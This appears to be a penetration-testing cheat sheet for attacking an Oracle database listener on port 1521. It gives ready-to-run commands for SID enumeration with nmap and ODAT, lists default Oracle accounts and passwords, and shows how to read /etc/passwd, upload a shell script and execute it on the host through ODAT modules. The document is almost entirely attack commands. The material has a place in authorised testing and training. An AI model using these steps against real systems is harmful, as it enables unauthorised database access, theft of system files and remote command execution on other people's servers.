# 🏛️ Port 1521 — Oracle TNS is Open

> Oracle Database — enumerate SIDs, try default credentials, escalate to OS command execution.

---

## Step 1: Nmap & SID Enumeration
```bash
nmap -sC -sV -p1521 <TARGET>
nmap --script oracle-sid-brute -p1521 <TARGET>

# ODAT tool
odat sidguesser -s <TARGET> -p 1521
```

## Step 2: Try Default Credentials
```
SYS:CHANGE_ON_INSTALL
SYSTEM:MANAGER
SCOTT:TIGER
HR:HR
```

```bash
odat passwordguesser -s <TARGET> -p 1521 -d <SID> --accounts-file accounts.txt
```

## Step 3: Connect
```bash
sqlplus <USER>/<PASS>@<TARGET>/<SID>
# or
odat dbmsadvisor -s <TARGET> -p 1521 -d <SID> -U <USER> -P <PASS>
```

## Step 4: File Read/Write & RCE
```bash
# Read files
odat ctxsys -s <TARGET> -p 1521 -d <SID> -U <USER> -P <PASS> --getFile /etc/passwd

# Upload files
odat utlfile -s <TARGET> -p 1521 -d <SID> -U <USER> -P <PASS> --putFile /tmp shell.sh

# Execute commands
odat externaltable -s <TARGET> -p 1521 -d <SID> -U <USER> -P <PASS> --exec /tmp shell.sh
```

> 📖 **Detailed notes:** [[Oracle TNS|Pentest-Notes-Protocols-And-Services-Oracle-Tns-Port-1521]]
